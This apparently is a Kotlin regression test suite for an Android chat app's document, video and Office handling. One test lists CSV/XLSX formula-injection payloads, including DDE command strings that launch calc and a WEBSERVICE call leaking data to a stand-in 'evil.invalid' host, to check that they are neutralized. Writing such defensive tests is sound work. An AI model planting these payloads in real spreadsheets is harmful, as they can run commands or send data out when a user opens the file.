// SPDX-License-Identifier: Apache-2.0
package com.harmony.qwen4

import android.media.MediaMetadataRetriever
import com.harmony.qwen4.data.ArabicTextNormalizer
import com.harmony.qwen4.data.AttachedDocument
import com.harmony.qwen4.data.ChatHistoryStore
import com.harmony.qwen4.data.DocumentChunker
import com.harmony.qwen4.data.DocumentKind
import com.harmony.qwen4.data.DocumentReader
import com.harmony.qwen4.data.HarmonyApiClient
import com.harmony.qwen4.data.InMemoryDocumentChunkIndex
import com.harmony.qwen4.data.MediaAttachment
import com.harmony.qwen4.data.MediaEncoder
import com.harmony.qwen4.data.OfficeDocumentExtractor
import com.harmony.qwen4.data.VisionPreset
import com.harmony.qwen4.data.WireChatMessage
import com.harmony.qwen4.mcp.McpToolBridge
import com.harmony.qwen4.ocr.WaraqaDocumentPage
import com.harmony.qwen4.ocr.WaraqaDocumentResult
import com.harmony.qwen4.office.DocxEngine
import com.harmony.qwen4.office.DocxParagraphSpec
import com.harmony.qwen4.office.DocxTableSpec
import com.harmony.qwen4.office.OfficeDocumentToolset
import com.harmony.qwen4.office.OfficePackageSecurity
import com.harmony.qwen4.office.OfficeSecurityException
import com.harmony.qwen4.office.PptxEngine
import com.harmony.qwen4.office.PptxSlideInput
import com.harmony.qwen4.office.XlsxEngine
import com.harmony.qwen4.office.XlsxSheetInput
import org.json.JSONObject
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotEquals
import org.junit.Assert.assertTrue
import org.junit.Assert.fail
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder
import org.xml.sax.helpers.DefaultHandler
import java.io.ByteArrayInputStream
import java.io.ByteArrayOutputStream
import java.io.File
import java.nio.ByteBuffer
import java.nio.ByteOrder
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

/**
 * Comprehensive regression suite covering every Android-side `[P0]`, `[P1]`, and `[P2]` finding
 * from the v4.1 real-world Document Parsing, OfficeCLI (`.xlsx`/`.csv`), SQLite FTS4, and Video
 * Understanding audit:
 * - `[P0-1]`: Underscore-free `"grx"` FTS4 trigrams, matchinfo('pcx') relevance ranking, DB v8
 *   upgrade reindex, and strictly off-Main-thread (`Dispatchers.IO`) document chunk retrieval.
 * - `[P0-2]`: `> 2 MiB` UTF-8/UTF-16 truncation boundary backtracking (0 mojibake) and bounded
 *   `InMemoryDocumentChunkIndex` retaining 100% of 2 MiB chunks with fast BM25 recall.
 * - `[P0-3]` & `[P2-2]`: `OPTION_CLOSEST_SYNC`-first frame extraction with duplicate-slot
 *   `OPTION_CLOSEST` fallback, unscaled fallback de-duplication, and 1-frame corrupt faststart dedup.
 * - `[P0-5]`: Multi-frame video token budget scaling (`video_max_tokens` + scaled `vision_max_tokens`).
 * - `[P1-1]`: DOCX headers/footers/footnotes, PPTX speaker notes + `presentation.xml` order + `<a:tbl>`
 *   Markdown tables, and XLSX uncached `<f>` formula display.
 * - `[P1-2]`: CSV/XLSX formula injection neutralization (`=`, `+`, `-`, `@`, `\t`, `\r`, DDE,
 *   `HYPERLINK`, `WEBSERVICE`) and safe `=IF(...)` evaluation.
 * - `[P1-3]`: Single-format compact `office_read` eliminating 4x payload bloat + safe pagination caps.
 * - `[P1-4]`, `[P1-7]`, `[P1-8]`, `[P2-4]`: PDF Arabic Lam-Alef & mixed BiDi repair, CRLF cleanup,
 *   non-empty CSV truncation warning, deferred scanned-PDF bitmap rendering until after Waraqa OCR,
 *   and genuine numeric `office_inspect mode="stats"`.
 * - `[P1-6]` & `[P2-3]`: Full package security validation inside `stageInputStreamIntoWorkspace`,
 *   UTF-32 BOM & BOM-less XXE detection, and hard `MAX_XML_DEPTH = 256` nesting cap.
 */
class V41DocsOfficeVideoHardeningUnitTest {

    @get:Rule
    val tempFolder = TemporaryFolder()

    private fun resolveAppFile(relativePath: String): File {
        val candidates = listOf(
            File(relativePath),
            File("app", relativePath),
            File("..", "app/$relativePath"),
        )
        return candidates.firstOrNull { it.isFile }
            ?: throw AssertionError("Could not locate $relativePath from cwd=${File(".").absolutePath}")
    }

    private fun buildZipBytes(entries: Map<String, ByteArray>): ByteArray {
        val baos = ByteArrayOutputStream()
        ZipOutputStream(baos).use { zos ->
            for ((name, bytes) in entries) {
                zos.putNextEntry(ZipEntry(name))
                zos.write(bytes)
                zos.closeEntry()
            }
        }
        return baos.toByteArray()
    }

    private fun encodeUtf32(text: String, bigEndian: Boolean, includeBom: Boolean): ByteArray {
        val cps = text.codePoints().toArray()
        val extra = if (includeBom) 1 else 0
        val buf = ByteBuffer.allocate((cps.size + extra) * 4)
            .order(if (bigEndian) ByteOrder.BIG_ENDIAN else ByteOrder.LITTLE_ENDIAN)
        if (includeBom) buf.putInt(0x0000FEFF)
        for (cp in cps) buf.putInt(cp)
        return buf.array()
    }

    // =========================================================================
    // [P0-1] Underscore-Free "grx" FTS4 Trigrams, MatchInfo Ranking & IO Offload
    // =========================================================================

    @Test
    fun p0_1_fts4TrigramsAndIdentifiersContainZeroUnderscoresAndRankByMatchInfoRelevance() {
        // 1. Underscore-free "grx" trigrams & underscore-free identifier tokens
        val docText = "Record REC_450 and LINE_0012000 for تقرير بالرياض 2026"
        val indexDoc = ArabicTextNormalizer.buildIndexDocument(docText)
        assertFalse("Index document must never contain underscore (splits FTS4 unicode61!)", indexDoc.contains('_'))
        assertTrue(indexDoc.contains("rec450"))
        assertTrue(indexDoc.contains("450"))
        assertTrue(indexDoc.contains("line0012000"))
        assertTrue(indexDoc.contains("0012000"))
        assertTrue(indexDoc.contains("${ArabicTextNormalizer.TRIGRAM_PREFIX}ريا"))
        assertFalse(indexDoc.contains("g_ريا"))

        val ftsQuery = ArabicTextNormalizer.buildFtsOrQuery("What is REC_450 and LINE_0012000 بالرياض?")
        assertFalse("FTS4 OR query must contain ZERO underscores: $ftsQuery", ftsQuery.contains('_'))
        assertTrue(ftsQuery.contains("rec450*"))
        assertTrue(ftsQuery.contains("line0012000*"))
        assertTrue(ftsQuery.contains(" OR "))
        // Every individual OR term is strictly alphanumeric (+ optional trailing '*')
        for (term in ftsQuery.split(" OR ")) {
            val bare = term.removeSuffix("*")
            assertTrue("Non-alphanumeric FTS term '$term'", bare.isNotEmpty() && bare.all { it.isLetterOrDigit() })
        }

        // 2. SQLite FTS4 matchinfo('pcx') binary relevance scoring ranks rare needle above common words
        fun makePcxBlob(phraseHits: List<Pair<Int, Int>>): ByteArray {
            // P phrases, C=1 column: [P, C, (hRow, hAll, dHit)...]
            val buf = ByteBuffer.allocate((2 + 3 * phraseHits.size) * 4).order(ByteOrder.LITTLE_ENDIAN)
            buf.putInt(phraseHits.size)
            buf.putInt(1)
            for ((hRow, dHit) in phraseHits) {
                buf.putInt(hRow)
                buf.putInt(hRow * dHit)
                buf.putInt(dHit)
            }
            return buf.array()
        }
        // Chunk 0 only matches ubiquitous word "line" (1275 docs); Chunk 950 matches "line" + rare "line0012000" (1 doc)
        val commonOnlyBlob = makePcxBlob(listOf(3 to 1275, 0 to 1, 0 to 1))
        val rareNeedleBlob = makePcxBlob(listOf(1 to 1275, 1 to 1, 1 to 1))
        val scoreCommon = ChatHistoryStore.scoreFts4MatchInfoPcx(commonOnlyBlob)
        val scoreRare = ChatHistoryStore.scoreFts4MatchInfoPcx(rareNeedleBlob)
        assertTrue("Rare needle chunk ($scoreRare) must outrank common-only chunk ($scoreCommon)", scoreRare > scoreCommon * 5.0)
        assertEquals(0.0, ChatHistoryStore.scoreFts4MatchInfoPcx(null), 1e-9)
        assertEquals(0.0, ChatHistoryStore.scoreFts4MatchInfoPcx(ByteArray(4)), 1e-9)

        // 3. DB_VERSION >= 8 migration reindexes stored normalized_text & rebuilds FTS tables
        assertTrue("DB_VERSION must be >= 8 for grx FTS4 reindex migration", ChatHistoryStore.DB_VERSION >= 8)
        val storeSrc = resolveAppFile("src/main/java/com/harmony/qwen4/data/ChatHistoryStore.kt").readText()
        assertTrue(storeSrc.contains("if (oldVersion < 8)"))
        assertTrue(storeSrc.contains("reindexNormalizedTextAndFtsForGrx(db)"))
        assertTrue(storeSrc.contains("matchinfo(doc_chunks_fts, 'pcx')"))
        assertFalse(
            "FTS4 doc chunk query must NOT blindly order by chunk_index ASC",
            storeSrc.substringAfter("if (docChunksFtsMode == MEM_FTS_4").substringBefore("override fun deleteDocumentChunks")
                .contains("ORDER BY d.chunk_index ASC"),
        )

        // 4. HarmonyViewModel runs ALL Turn-0 large-doc scoring & follow-up retrieval strictly on Dispatchers.IO
        val vmSrc = resolveAppFile("src/main/java/com/harmony/qwen4/ui/HarmonyViewModel.kt").readText()
        val completeSend = vmSrc.substringAfter("private fun completeSendMessageInternal(")
            .substringBefore("fun regenerateFrom(")
        assertFalse("completeSendMessageInternal must not run DocumentChunker on Main", completeSend.contains("DocumentChunker.chunkDocument("))
        assertFalse("completeSendMessageInternal must not score large docs on Main", completeSend.contains("selectAndBuildLargeDocumentBlock("))
        assertFalse("completeSendMessageInternal must not retrieve follow-up chunks on Main", completeSend.contains("retrieveFollowUpChunksBlock("))
        val sendInternal = vmSrc.substringAfter("private fun sendMessageInternal(")
            .substringBefore("private fun completeSendMessageInternal(")
        assertTrue(sendInternal.contains("needsLargeDocTurn0Io"))
        assertTrue(sendInternal.contains("selectAndBuildLargeDocumentBlock("))
        assertTrue(sendInternal.contains("retrieveFollowUpChunksBlock("))
    }

    // =========================================================================
    // [P0-2] > 2 MiB UTF-8 Boundary Backtracking & Full 2 MiB In-Mem RAG Recall
    // =========================================================================

    @Test
    fun p0_2_truncatedUtf8MultiByteBacktrackingPreventsWindows1256MojibakeAcrossAllShifts() {
        val baseLine = "LINE_0000001: Harmony giant text stress test — اختبار النص الضخم بحجم ثلاثين ميجابايت 🔥\n"
        val fullBytes = baseLine.repeat(40).toByteArray(Charsets.UTF_8)

        // Slice at every single byte offset inside Arabic 2-byte (0xD8/0xD9), em-dash 3-byte (0xE2), and emoji 4-byte (0xF0)
        for (cutLen in 120..220) {
            val rawCut = fullBytes.copyOf(cutLen)
            val doc = DocumentReader.parseTextBytes(
                displayName = "giant_shift_$cutLen.txt",
                bytes = rawCut,
                kind = DocumentKind.TEXT,
                truncated = true,
            )
            assertTrue("Must retain clean Arabic at cut=$cutLen: ${doc.extractedText.take(120)}", doc.extractedText.contains("اختبار النص الضخم"))
            assertFalse("Must NEVER fall back to Windows-1256 mojibake at cut=$cutLen", doc.extractedText.contains("ط§ط®طھط¨ط§ط±"))
            assertTrue(doc.warningNote.contains("2 MiB"))
        }

        // UTF-16LE BOM odd-byte cut & dangling high-surrogate cut also backtrack cleanly
        val utf16WithEmoji = byteArrayOf(0xFF.toByte(), 0xFE.toByte()) + "مرحباً 🔥".toByteArray(Charsets.UTF_16LE)
        val oddCut = utf16WithEmoji.copyOf(utf16WithEmoji.size - 1)
        val trimmedUtf16 = DocumentReader.trimTruncatedBytesToCharBoundary(oddCut)
        assertEquals(0, trimmedUtf16.size % 2)
        val decodedUtf16 = DocumentReader.decodeTextWithFallback(trimmedUtf16)
        assertTrue(decodedUtf16.startsWith("مرحباً"))
        assertFalse(decodedUtf16.any { it.isHighSurrogate() || it.isLowSurrogate() })
    }

    @Test
    fun p0_2_inMemoryChunkIndexRetainsAllTwoMiBChunksAndFindsTailNeedleFast() {
        // Synthesize ~1.9 MiB UTF-8 bilingual document (~1,200+ chunks) with unique needle in the very last chunk!
        val fullText = buildString(1_950_000) {
            for (i in 1..20_000) {
                if (i % 15 == 1) append("[Section ${(i / 15) + 1}]\n")
                append("LINE_")
                append(i.toString().padStart(7, '0'))
                append(": Harmony stress benchmark record — سجل اختبار الأداء رقم ")
                append(i)
                if (i == 20_000) {
                    append(" SECRET_TAIL_TOKEN_ZETA999")
                }
                append("\n\n")
            }
        }
        val doc = AttachedDocument(
            id = "giant-2mb",
            displayName = "adv_13_giant.txt",
            kind = DocumentKind.TEXT,
            badgeText = "Text",
            extractedText = fullText,
            estimatedTokens = 500_000,
            isLargeDocument = true,
        )
        val chunks = DocumentChunker.chunkDocument(convId = "conv_giant", doc = doc)
        assertTrue("Expected > 1,100 chunks for ~1.9 MiB doc, got ${chunks.size}", chunks.size > 1_100)

        val ramIndex = InMemoryDocumentChunkIndex()
        ramIndex.insertDocumentChunks(chunks)
        assertEquals("Zero chunks should be dropped on a 2 MiB doc!", 0, ramIndex.droppedChunkCount())
        assertTrue(ramIndex.currentEstimatedBytes() in 1..InMemoryDocumentChunkIndex.MAX_RAM_BYTES)

        val t0 = System.nanoTime()
        val hits = ramIndex.searchDocumentChunks(
            convId = "conv_giant",
            ftsQuery = ArabicTextNormalizer.buildFtsOrQuery("What is on LINE_0020000?"),
            rawQuery = "What is on LINE_0020000?",
            limit = 5,
        )
        val elapsedMs = (System.nanoTime() - t0) / 1_000_000L
        assertTrue("Expected needle hit in tail chunk", hits.isNotEmpty())
        assertTrue(
            "Top hit must be the LINE_0020000 tail chunk, got: ${hits.first().chunk.text.take(120)}",
            hits.first().chunk.text.contains("LINE_0020000") && hits.first().chunk.text.contains("SECRET_TAIL_TOKEN_ZETA999"),
        )
        assertTrue("Fast BM25 search over ${chunks.size} chunks must finish well under 1s, took ${elapsedMs}ms", elapsedMs < 1_000L)

        // Evicts oldest OTHER conversation cleanly when RAM cap is tight
        val boundedIdx = InMemoryDocumentChunkIndex(maxRamBytes = 12_000)
        boundedIdx.insertDocumentChunks(chunks.take(3).map { it.copy(convId = "old_conv") })
        assertTrue(boundedIdx.hasDocumentChunks("old_conv"))
        boundedIdx.insertDocumentChunks(chunks.take(3).map { it.copy(convId = "new_conv") })
        assertTrue(boundedIdx.hasDocumentChunks("new_conv"))
        assertTrue(boundedIdx.currentEstimatedBytes() <= 12_000)
    }

    // =========================================================================
    // [P0-3] & [P2-2] Sync-First Video Extraction & 1-Frame Corrupt Faststart Dedup
    // =========================================================================

    @Test
    fun p0_3_and_p2_2_syncFirstExtractionFingerprintAndCorruptSingleFrameDeduplication() {
        assertEquals(MediaMetadataRetriever.OPTION_CLOSEST_SYNC, MediaEncoder.FRAME_EXTRACT_PRIMARY_OPTION)
        assertEquals(MediaMetadataRetriever.OPTION_CLOSEST, MediaEncoder.FRAME_EXTRACT_FALLBACK_OPTION)

        // Frame fingerprint stability (identical / 1-bit dither match; real motion differs)
        val frameA = IntArray(64) { 0xFF102030.toInt() }
        val frameADither = IntArray(64) { 0xFF112131.toInt() } // within 3-bit quantization tolerance
        val frameB = IntArray(64) { 0xFF804020.toInt() }
        val fpA = MediaEncoder.computeFrameFingerprintFromSamples(768, 432, frameA)
        val fpADither = MediaEncoder.computeFrameFingerprintFromSamples(768, 432, frameADither)
        val fpB = MediaEncoder.computeFrameFingerprintFromSamples(768, 432, frameB)
        assertEquals(fpA, fpADither)
        assertNotEquals(fpA, fpB)

        // Corrupt faststart clip (12 planned frames, only 1 decoded OR 2 identical copies decoded) -> 1-frame IMAGE!
        val singleFrameOut = MediaEncoder.finalizeExtractedVideoFrames(
            frames = listOf("data:image/jpeg;base64,AAA"),
            fingerprints = listOf(fpA),
            plannedFrameCount = 12,
            durationMs = 30_000L,
        )!!
        assertEquals(MediaAttachment.Kind.IMAGE, singleFrameOut.kind)
        assertEquals(1, singleFrameOut.dataUris.size)
        assertEquals("Video snapshot (1f)", singleFrameOut.label)

        val dupCorruptOut = MediaEncoder.finalizeExtractedVideoFrames(
            frames = listOf("data:image/jpeg;base64,AAA", "data:image/jpeg;base64,AAA"),
            fingerprints = listOf(fpA, fpA),
            plannedFrameCount = 12,
            durationMs = 30_000L,
        )!!
        assertEquals(MediaAttachment.Kind.IMAGE, dupCorruptOut.kind)
        assertEquals(1, dupCorruptOut.dataUris.size)

        // Healthy 12-frame clip (even if visually static) stays Kind.VIDEO with 12 frames & accurate fps!
        val healthyStatic = MediaEncoder.finalizeExtractedVideoFrames(
            frames = List(12) { "data:image/jpeg;base64,S$it" },
            fingerprints = List(12) { fpA },
            plannedFrameCount = 12,
            durationMs = 12_000L,
        )!!
        assertEquals(MediaAttachment.Kind.VIDEO, healthyStatic.kind)
        assertEquals(12, healthyStatic.dataUris.size)
        assertEquals(1.0, healthyStatic.fps, 1e-6)

        // Source check: unscaled fallback uses getFrameAtTime, NOT duplicate getScaledFrameAtTime(..., OPTION_CLOSEST_SYNC)
        val encSrc = resolveAppFile("src/main/java/com/harmony/qwen4/data/MediaEncoder.kt").readText()
        assertTrue(encSrc.contains("retriever.getFrameAtTime(ts, MediaMetadataRetriever.OPTION_CLOSEST_SYNC)"))
    }

    // =========================================================================
    // [P0-5] Video Token Budget Scaling in HarmonyApiClient
    // =========================================================================

    @Test
    fun p0_5_videoRequestsScaleTokenBudgetAndEmitVideoMaxTokensWithoutAffectingStillImages() {
        assertEquals(384, HarmonyApiClient.computeVideoTokenBudget(VisionPreset.FAST.maxTokens, 8))
        assertEquals(768, HarmonyApiClient.computeVideoTokenBudget(VisionPreset.BALANCED.maxTokens, 12))
        assertEquals(1536, HarmonyApiClient.computeVideoTokenBudget(VisionPreset.DETAILED.maxTokens, 16))

        // Video turn: emits video_max_tokens & scaled vision_max_tokens (NEVER crushed 64/128/256!)
        val videoAtt = MediaAttachment(
            kind = MediaAttachment.Kind.VIDEO,
            label = "Video (12f)",
            dataUris = List(12) { "data:image/jpeg;base64,F$it" },
            fps = 0.8,
        )
        val vidJson = JSONObject(
            HarmonyApiClient.buildChatRequestJson(
                model = "qwen4-35b-a3b",
                messages = listOf(WireChatMessage("user", "What happens in this video?", listOf(videoAtt))),
                reasoningEffort = "medium",
                visionMaxTokens = VisionPreset.BALANCED.maxTokens,
                includeHarmonyExtensions = true,
            ),
        )
        // Video turn (#304): emits video_max_tokens + video_max_pixels while preserving per-image vision_max_tokens!
        assertEquals(768, vidJson.getInt("video_max_tokens"))
        assertEquals(768L * HarmonyApiClient.VIDEO_VOLUME_PIXELS_PER_TOKEN, vidJson.getLong("video_max_pixels"))
        assertEquals(128, vidJson.getInt("vision_max_tokens"))

        // Still image turn: preserves exact still-image budget (128) and omits video_max_tokens
        val imgAtt = MediaAttachment(MediaAttachment.Kind.IMAGE, "Photo", listOf("data:image/jpeg;base64,IMG"))
        val imgJson = JSONObject(
            HarmonyApiClient.buildChatRequestJson(
                model = "qwen4-35b-a3b",
                messages = listOf(WireChatMessage("user", "Describe photo", listOf(imgAtt))),
                reasoningEffort = "medium",
                visionMaxTokens = VisionPreset.BALANCED.maxTokens,
                includeHarmonyExtensions = true,
            ),
        )
        assertEquals(128, imgJson.getInt("vision_max_tokens"))
        assertFalse(imgJson.has("video_max_tokens"))

        // Custom OpenAI endpoint omits both Harmony extensions
        val customJson = JSONObject(
            HarmonyApiClient.buildChatRequestJson(
                model = "gpt-4o",
                messages = listOf(WireChatMessage("user", "Inspect", listOf(videoAtt))),
                reasoningEffort = "off",
                visionMaxTokens = VisionPreset.BALANCED.maxTokens,
                includeHarmonyExtensions = false,
            ),
        )
        assertFalse(customJson.has("video_max_tokens"))
        assertFalse(customJson.has("vision_max_tokens"))
    }

    // =========================================================================
    // [P1-1] Complete OfficeDocumentExtractor (DOCX Hdr/Ftr/Notes, PPTX, XLSX <f>)
    // =========================================================================

    @Test
    fun p1_1_officeExtractorExtractsDocxHeadersFootersFootnotesPptxOrderTablesNotesAndXlsxUncachedFormulas() {
        // 1. DOCX with header1.xml, document.xml, footnotes.xml (with separator noise), and footer1.xml
        val docxZip = buildZipBytes(
            mapOf(
                "word/header1.xml" to """<w:hdr xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:p><w:r><w:t>CONFIDENTIAL HEADER 2026</w:t></w:r></w:p></w:hdr>""".toByteArray(),
                "word/document.xml" to """<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Main body paragraph</w:t></w:r></w:p></w:body></w:document>""".toByteArray(),
                "word/footnotes.xml" to """<w:footnotes xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:footnote w:type="separator" w:id="-1"><w:p><w:r><w:t>SEP_NOISE</w:t></w:r></w:p></w:footnote><w:footnote w:id="1"><w:p><w:r><w:t>Footnote citation: Qwen4 paper</w:t></w:r></w:p></w:footnote></w:footnotes>""".toByteArray(),
                "word/footer1.xml" to """<w:ftr xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:p><w:r><w:t>FOOTER PAGE COPYRIGHT</w:t></w:r></w:p></w:ftr>""".toByteArray(),
            ),
        )
        val docxRes = OfficeDocumentExtractor.extract(ByteArrayInputStream(docxZip), OfficeDocumentExtractor.Format.DOCX)
        assertTrue(docxRes.markdown.contains("CONFIDENTIAL HEADER 2026"))
        assertTrue(docxRes.markdown.contains("Main body paragraph"))
        assertTrue(docxRes.markdown.contains("Footnote citation: Qwen4 paper"))
        assertFalse("Word footnote separator boilerplate must be skipped", docxRes.markdown.contains("SEP_NOISE"))
        assertTrue(docxRes.markdown.contains("FOOTER PAGE COPYRIGHT"))

        // 2. PPTX honoring presentation.xml slide order (slide2 BEFORE slide1), <a:tbl> GFM table, & speaker notes
        val presXml = """
            <p:presentation xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
              <p:sldIdLst>
                <p:sldId id="256" r:id="rId2"/>
                <p:sldId id="257" r:id="rId1"/>
              </p:sldIdLst>
            </p:presentation>
        """.trimIndent()
        val presRels = """
            <Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
              <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/slide" Target="slides/slide1.xml"/>
              <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/slide" Target="slides/slide2.xml"/>
            </Relationships>
        """.trimIndent()
        val slide1 = """
            <p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main">
              <p:cSld><p:spTree><p:sp><p:txBody><a:p><a:r><a:t>LATER_SLIDE_CONTENT</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld>
            </p:sld>
        """.trimIndent()
        val slide2 = """
            <p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main">
              <p:cSld><p:spTree>
                <p:sp><p:txBody><a:p><a:r><a:t>FIRST_IN_PRESENTATION_ORDER</a:t></a:r></a:p></p:txBody></p:sp>
                <p:graphicFrame><a:graphic><a:graphicData><a:tbl>
                  <a:tr><a:tc><a:txBody><a:p><a:r><a:t>Metric</a:t></a:r></a:p></a:txBody></a:tc><a:tc><a:txBody><a:p><a:r><a:t>Score</a:t></a:r></a:p></a:txBody></a:tc></a:tr>
                  <a:tr><a:tc><a:txBody><a:p><a:r><a:t>Latency</a:t></a:r></a:p></a:txBody></a:tc><a:tc><a:txBody><a:p><a:r><a:t>12ms</a:t></a:r></a:p></a:txBody></a:tc></a:tr>
                </a:tbl></a:graphicData></a:graphic></p:graphicFrame>
              </p:spTree></p:cSld>
            </p:sld>
        """.trimIndent()
        val slide2Rels = """
            <Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
              <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/notesSlide" Target="../notesSlides/notesSlide2.xml"/>
            </Relationships>
        """.trimIndent()
        val notesSlide2 = """
            <p:notes xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main">
              <p:cSld><p:spTree><p:sp><p:txBody>
                <a:p><a:r><a:t>SPEAKER_NOTE_SECRET_77</a:t></a:r></a:p>
                <a:p><a:fld type="slidenum"><a:t>2</a:t></a:fld></a:p>
              </p:txBody></p:sp></p:spTree></p:cSld>
            </p:notes>
        """.trimIndent()
        val pptxZip = buildZipBytes(
            mapOf(
                "ppt/presentation.xml" to presXml.toByteArray(),
                "ppt/_rels/presentation.xml.rels" to presRels.toByteArray(),
                "ppt/slides/slide1.xml" to slide1.toByteArray(),
                "ppt/slides/slide2.xml" to slide2.toByteArray(),
                "ppt/slides/_rels/slide2.xml.rels" to slide2Rels.toByteArray(),
                "ppt/notesSlides/notesSlide2.xml" to notesSlide2.toByteArray(),
            ),
        )
        val pptxRes = OfficeDocumentExtractor.extract(ByteArrayInputStream(pptxZip), OfficeDocumentExtractor.Format.PPTX)
        assertTrue(
            "presentation.xml slide order must place FIRST_IN_PRESENTATION_ORDER before LATER_SLIDE_CONTENT",
            pptxRes.markdown.indexOf("FIRST_IN_PRESENTATION_ORDER") < pptxRes.markdown.indexOf("LATER_SLIDE_CONTENT"),
        )
        assertTrue("PPTX <a:tbl> must render as Markdown table", pptxRes.markdown.contains("| Metric | Score |") && pptxRes.markdown.contains("| Latency | 12ms |"))
        assertTrue("PPTX speaker notes must be extracted", pptxRes.markdown.contains("SPEAKER_NOTE_SECRET_77"))

        // 3. XLSX uncached <f> formula displayed as =<formula> instead of blank
        val xlsxZip = buildZipBytes(
            mapOf(
                "xl/workbook.xml" to """<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheets><sheet name="Calc" sheetId="1"/></sheets></workbook>""".toByteArray(),
                "xl/worksheets/sheet1.xml" to """
                    <worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData>
                      <row r="1"><c r="A1"><v>200</v></c><c r="B1"><v>400</v></c></row>
                      <row r="2"><c r="A2"><f>SUM(A1:B1)</f><v>600</v></c><c r="B2"><f>AVERAGE(A1:B1)</f></c></row>
                    </sheetData></worksheet>
                """.trimIndent().toByteArray(),
            ),
        )
        val xlsxRes = OfficeDocumentExtractor.extract(ByteArrayInputStream(xlsxZip), OfficeDocumentExtractor.Format.XLSX)
        assertTrue("Cached formula value 600 must stay intact", xlsxRes.markdown.contains("| 600 | =AVERAGE(A1:B1) |"))
    }

    // =========================================================================
    // [P1-2] XLSX Formula Injection Neutralization & Safe =IF(...) Evaluation
    // =========================================================================

    @Test
    fun p1_2_xlsxNeutralizesCsvFormulaInjectionAndEvaluatesSafeIfFormulas() {
        // 1. Dangerous DDE / HYPERLINK / WEBSERVICE / +, -, @, \t, \r injection payloads NEVER become <f> tags!
        val injectFile = File(tempFolder.root, "csv_inject_guard.xlsx")
        XlsxEngine.create(
            outFile = injectFile,
            sheets = listOf(
                XlsxSheetInput(
                    name = "Imported",
                    rows = listOf(
                        listOf("User", "Payload"),
                        listOf("a", "=CMD|' /C calc'!A0"),
                        listOf("b", "=HYPERLINK(\"http://evil.invalid\",\"Click\")"),
                        listOf("c", "=WEBSERVICE(\"http://evil.invalid/leak\")"),
                        listOf("d", "+1+cmd|' /C calc'!A0"),
                        listOf("e", "-1+cmd|' /C calc'!A0"),
                        listOf("f", "@SUM(1+1)*cmd|' /C calc'!A0"),
                        listOf("g", "\t=1+1"),
                        listOf("h", "\r=1+1"),
                    ),
                ),
            ),
        )
        assertTrue(OfficePackageSecurity.validateFile(injectFile).ok)
        val sheetXml = String(OfficePackageSecurity.readZipSafely(injectFile).getValue("xl/worksheets/sheet1.xml"), Charsets.UTF_8)
        assertFalse("Malicious payloads must NEVER emit executable <f> XML tags!", sheetXml.contains("<f>"))
        assertEquals(0, XlsxEngine.inspect(injectFile).getJSONArray("sheets").getJSONObject(0).getInt("formulas"))

        // CSV output neutralizes formula-trigger prefixes with leading apostrophe
        val csvOut = XlsxEngine.readRange(injectFile, format = XlsxEngine.FORMAT_CSV).getString("csv")
        assertTrue(csvOut.contains("'=CMD|"))
        assertTrue(csvOut.contains("'=HYPERLINK("))

        // 2. Explicit allowFormulas = false keeps even =SUM(...) as literal string
        val literalFile = File(tempFolder.root, "literal_csv.xlsx")
        XlsxEngine.create(
            outFile = literalFile,
            sheets = listOf(
                XlsxSheetInput(
                    name = "RawCSV",
                    rows = listOf(listOf("Expr"), listOf("=SUM(A1:A1)")),
                    allowFormulas = false,
                ),
            ),
        )
        val litXml = String(OfficePackageSecurity.readZipSafely(literalFile).getValue("xl/worksheets/sheet1.xml"), Charsets.UTF_8)
        assertFalse("allowFormulas=false must never emit <f>", litXml.contains("<f>"))

        // 3. Safe =IF(...) evaluation works for Arabic & English strings, comparisons, and nested functions!
        val calcFile = File(tempFolder.root, "arabic_if_eval.xlsx")
        XlsxEngine.create(
            outFile = calcFile,
            sheets = listOf(
                XlsxSheetInput(
                    name = "المبيعات",
                    rows = listOf(
                        listOf("الفرع", "الإيراد", "التقييم", "مكافأة"),
                        listOf("الرياض", 3000, "=IF(B2>=2000,\"ممتاز\",\"جيد\")", "=IF(B2>=2000,B2*0.1,0)"),
                        listOf("جدة", 1500, "=IF(B3>=2000,\"ممتاز\",\"جيد\")", "=IF(AND(B3>=1000,B3<2000),100,0)"),
                        listOf("الإجمالي", "=SUM(B2:B3)", "=IF(AVERAGE(B2:B3)>=2000,\"حقق الهدف\",\"تحت الهدف\")", "=SUM(D2:D3)"),
                    ),
                ),
            ),
        )
        assertTrue(OfficePackageSecurity.validateFile(calcFile).ok)
        val mdRead = XlsxEngine.readRange(calcFile, format = XlsxEngine.FORMAT_MARKDOWN)
        val md = mdRead.getString("markdown")
        assertTrue("Expected Riyadh =IF evaluated to ممتاز:\n$md", md.contains("| الرياض | 3000 | ممتاز | 300 |"))
        assertTrue("Expected Jeddah =IF evaluated to جيد:\n$md", md.contains("| جدة | 1500 | جيد | 100 |"))
        assertTrue("Expected Total =IF(AVERAGE(...)) evaluated to حقق الهدف:\n$md", md.contains("| الإجمالي | 4500 | حقق الهدف | 400 |"))
    }

    // =========================================================================
    // [P1-3] & [P2-4] Compact Single-Format office_read & Distinct stats Mode
    // =========================================================================

    @Test
